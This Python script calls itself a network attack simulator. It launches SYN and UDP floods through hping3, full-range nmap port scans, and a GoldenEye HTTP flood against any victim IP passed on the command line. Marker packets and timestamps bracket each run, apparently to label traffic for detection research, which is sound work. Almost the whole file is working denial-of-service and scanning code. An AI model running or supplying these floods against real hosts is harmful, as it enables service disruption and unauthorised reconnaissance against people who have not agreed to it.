from scapy.all import send, IP, TCP
from scapy.layers.inet6 import IPv6
from datetime import datetime, timezone, timedelta
from os import system
from time import sleep
from ipaddress import ip_address
from subprocess import Popen


def send_marker(marker_type, victim_ip):
    try:
        ip_obj = ip_address(victim_ip)
        is_ipv6 = ip_obj.version == 6
    except ValueError:
        raise ValueError(f"Invalid IP address: {victim_ip}")
    if is_ipv6:
        ip_layer = IPv6(dst=victim_ip)
    else:
        ip_layer = IP(dst=victim_ip, tos=0x10)
    marker_packet = ip_layer / TCP(
        dport=9999,  # Special port for markers
        flags="E",  # Flags ECN-Echo (not common)
        seq=0x4D41524B if marker_type == "start"
        else 0x454E444D  # "MARK" o "ENDM"
    )
    send(marker_packet, verbose=0)


def syn_flood(victim_ip, duration):
    send_marker("start", victim_ip)
    print("Launching SYN Flood...")
    start_time = datetime.now(timezone.utc).isoformat()
    system(f"hping3 -S -p 80 --flood {victim_ip} &")
    sleep(duration)
    system("pkill hping3")
    sleep(2)
    send_marker("end", victim_ip)
    end_time = datetime.now(timezone.utc).isoformat()
    print("Attack complete")
    return start_time, end_time


def udp_flood(victim_ip, duration):
    send_marker("start", victim_ip)
    print("Launching UDP Flood...")
    start_time = datetime.now(timezone.utc).isoformat()
    system(f"hping3 --udp -p 53 --flood {victim_ip} &")
    sleep(duration)
    system("pkill hping3")
    sleep(2)
    send_marker("end", victim_ip)
    end_time = datetime.now(timezone.utc).isoformat()
    print("Attack complete")
    return start_time, end_time


def port_scan(victim_ip, duration):
    send_marker("start", victim_ip)
    print("Launching Port Scanning...")
    start_time = datetime.now(timezone.utc)
    end_time_target = start_time + timedelta(seconds=duration)
    while datetime.now(timezone.utc) < end_time_target:
        proc = Popen(
            ["nmap", "-p", "1-65535", victim_ip, "-Pn", "--max-retries", "0"]
        )
        while proc.poll() is None and \
                datetime.now(timezone.utc) < end_time_target:
            sleep(1)
        if proc.poll() is None:
            proc.terminate()
    sleep(2)
    send_marker("end", victim_ip)
    end_time = datetime.now(timezone.utc).isoformat()
    print("Attack complete")
    return start_time.isoformat(), end_time


def data_volume(victim_ip, duration):
    send_marker("start", victim_ip)
    print("Launching Data Volume attack...")
    start_time = datetime.now(timezone.utc).isoformat()
    system(f"goldeneye http://{victim_ip} -w 5 -s 5 &")
    sleep(duration)
    system("pkill goldeneye")
    sleep(2)
    send_marker("end", victim_ip)
    end_time = datetime.now(timezone.utc).isoformat()
    print("Attack complete")
    return start_time, end_time


attack_functions = {
    "syn_flood": syn_flood,
    "udp_flood": udp_flood,
    "port_scan": port_scan,
    "data_volume": data_volume,
}


if __name__ == "__main__":
    from argparse import ArgumentParser
    parser = ArgumentParser(description="Simulate a network attack")
    parser.add_argument("victim_ip", help="IP address of the victim")
    parser.add_argument("--type", default="syn_flood",
                        choices=["syn_flood", "udp_flood", "port_scan",
                                 "data_volume"],
                        help="Type of attack (default: syn_flood)")
    parser.add_argument("--duration", type=int, default=60,
                        help="Duration of the attack in seconds (default: 60)")
    args = parser.parse_args()
    try:
        attack_fn = attack_functions.get(args.type)
        start, end = attack_fn(args.victim_ip, args.duration)
        print("Attack started at:", start)
        print("Attack ended at:", end)
    except Exception as e:
        print("Error while running attack simulation: " + str(e))
